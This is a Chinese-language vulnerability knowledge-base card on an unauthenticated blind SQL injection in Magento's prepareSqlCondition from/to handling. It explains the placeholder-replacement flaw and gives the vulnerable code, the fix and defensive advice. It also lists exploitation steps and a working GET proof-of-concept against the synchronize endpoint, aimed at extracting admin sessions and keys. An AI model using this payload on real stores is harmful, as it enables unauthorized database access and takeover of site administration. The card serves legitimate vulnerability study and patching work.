---
id: web-generic-sqli-magento-preparesqlcondition-from-to-placeholder-sqli
title: Magento prepareSqlCondition from/to 条件构建缺陷：quoteInto 全量替换 ? 把 to 值挤出引号，前台 synchronize 未授权 SQL 盲注
type: scenario
domain: web
path: web/generic/sqli
technique: magento-preparesqlcondition-from-to-questionmark-replace-sqli
tags:
- sqli
- php
- magento
- orm
- query-builder
- placeholder
- unauthenticated
- blind-sqli
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-16'
updated: '2026-12-17'
affected_versions: 2.2.x, 2.1.x, 1.1（原文：2.3.1 修复，漏洞代码自 1.x 起存在）
verification:
  verified_by: V1339
  verified_at: '2026-12-17T01:18:13+08:00'
  notes: 已对照原文与截图核对：prepareSqlCondition 的 from/to 处理把已生成 from 串再次交给 _prepareQuotedSqlCondition→quoteInto 全量替换 ?，from 值含 ? 时 to 值落引号外；前台入口 Catalog\Controller\Product\Frontend\Action\Synchronize（ids/type_id），PoC 与截图一致；affected_versions 2.2.x/2.1.x/1.1 与原文“为2.2.x, 2.1.x和1.1推出补丁、2.3.1 修复、漏洞自 1.x 存在”相符；dedup 复核非同链。
url: /docs/web/generic/sqli/web-generic-sqli-magento-preparesqlcondition-from-to-placeholder-sqli/
draft: false
kb_aliases:
- Magento SQLi
- prepareSqlCondition SQL 注入
- quoteInto 问号替换注入
- from to 条件注入
- Magento 前台 SQL 盲注
---

## 一句话结论

Magento 的 SQL 条件构建器 `Magento\Framework\DB\Adapter\Pdo\Mysql::prepareSqlCondition()` 在处理 `from`/`to` 双条件时，把已生成的 from 查询串整段当作模板再交给 `quoteInto()`（替换其中所有 `?`）：当 from 值里带 `?` 时，这个 `?` 会被替换成 to 的带引号值并落在引号之外，从而把 to 值挤成 SQL 语句，形成前台未授权 SQL 盲注。

## 原理

- 漏洞代码（`vendor/magento/framework/DB/Adapter/Pdo/Mysql.php`，原文称 2907 行附近）：

```php
if (isset($condition['from'])) {
    $from  = $this->_prepareSqlDateCondition($condition, 'from');
    $query = $this->_prepareQuotedSqlCondition($conditionKeyMap['from'], $from, $fieldName);
}
if (isset($condition['to'])) {
    $query .= empty($query) ? '' : ' AND ';
    $to     = $this->_prepareSqlDateCondition($condition, 'to');
    $query = $this->_prepareQuotedSqlCondition($query . $conditionKeyMap['to'], $to, $fieldName); // 漏洞点
}
```

- `_prepareQuotedSqlCondition($text, $value, $fieldName)` 做两件事：`$this->quoteInto($text, $value)` 后再 `str_replace('{{fieldName}}', $fieldName, $sql)`。`quoteInto` 会把 `$text` 中的**所有** `?` 替换成带引号的 `$value`。
- from 条件先生成 `price >= 'from值'`。若 from 值含 `?`（如 `x?`），这个 `?` 就在已经带引号的字符串里。处理 to 时，`$query . " AND {{fieldName}} <= ?"` 整体作为 `$text` 传入 `quoteInto($text, $to)`，于是 from 值里的 `?` 也被替换成 to 的带引号值（如 `' OR 1=1 -- -'`），结果变成 `price >= 'x' OR 1=1 -- -'' AND ...`：to 值落在引号外成为 SQL 语法。
- 对照示例：

```php
$db->prepareSqlCondition('price', ['from' => 'some?value', 'to' => 'BROKEN']);
# => "price >= 'some'BROKEN'value' AND price <= 'BROKEN'"

$db->prepareSqlCondition('price', ['from' => 'x?', 'to' => ' OR 1=1 -- -']);
# => "price >= 'x' OR 1=1 -- -'' AND price <= ' OR 1=1 -- -'"
```

- 正确写法应为 `$query = $query . $this->_prepareQuotedSqlCondition($conditionKeyMap['to'], $to, $fieldName);`（不把 from 串再当模板）。

## 触发条件

- 应用调用 Magento 的 `prepareSqlCondition()` 且 `from`、`to` 两个值可被攻击者控制（或攻击者能构造出含 `?` 的 from 值）。
- 能走到 `addFieldToFilter()` → `_translateCondition` → `_getConditionSql` → `prepareSqlCondition` 的数据流。
- 本文前台入口：`Magento\Catalog\Controller\Product\Frontend\Action\Synchronize::execute()` 接收 `ids` 数组参数和 `type_id`，经 `syncActions` → `addFieldToFilter('product_id', getProductIdsByActions($productsData))` 到达 sink。

## 利用步骤

1. 确认 Magento 版本与路由 `/catalog/product_frontend_action/synchronize` 可访问。
2. 构造 `ids[0][product_id][from]=?` 与 `ids[0][product_id][to]=<注入>`，`type_id=recently_products`（附带 `ids[0][added_at]=` 满足条件结构）。
3. 先验证：`to=))) OR (SELECT 1 UNION SELECT 2 FROM DUAL WHERE 1=1) -- -`，观察响应/时序差异确认注入。
4. 因响应不回显，用布尔/时间盲注逐字提取数据库内容（如管理员会话、哈希密钥），再登入后台。
5. 原文附带公开利用脚本（magento-sqli.py）。

## PoC

```text
GET /catalog/product_frontend_action/synchronize?type_id=recently_products&ids[0][added_at]=&ids[0][product_id][from]=?&ids[0][product_id][to]=))) OR (SELECT 1 UNION SELECT 2 FROM DUAL WHERE 1=1) -- - HTTP/1.1
Host: magento2website.com
```

完整 URL：

```text
https://magento2website.com/catalog/product_frontend_action/synchronize?type_id=recently_products&ids[0][added_at]=&ids[0][product_id][from]=?&ids[0][product_id][to]=))) OR (SELECT 1 UNION SELECT 2 FROM DUAL WHERE 1=1) -- -
```

## 变体与关联

- 修复（原文补丁）：把 `$query = $this->_prepareQuotedSqlCondition($query . $conditionKeyMap['to'], $to, $fieldName);` 改为 `$query = $query . $this->_prepareQuotedSqlCondition($conditionKeyMap['to'], $to, $fieldName);`。
- 同类思路：SQL builder 中「已拼接好的片段再当模板做占位符替换」会造成占位符串扰（本卡为 `?` 全量替换）；其他 ORM 的 where 数组条件也值得按此模式审计。
- 原文称该漏洞代码自 Magento 1.x 即存在；2.3.1 修复，2.2.x、2.1.x、1.1 发布补丁。

## 检测与防御

- 检测：审计 `quoteInto`/`prepareSqlCondition` 的 from/to 分支是否把 `$query` 再次传入占位符替换；关注 `ids[...][...][from]`、`[to]` 等数组参数。
- 防御：打官方补丁（2.3.1 或对应 2.2.x/2.1.x/1.1 补丁）；参数化查询，占位符替换只对单条模板做；对 from/to 值做类型校验（日期/数字），拒绝 `?` 等占位符字符。
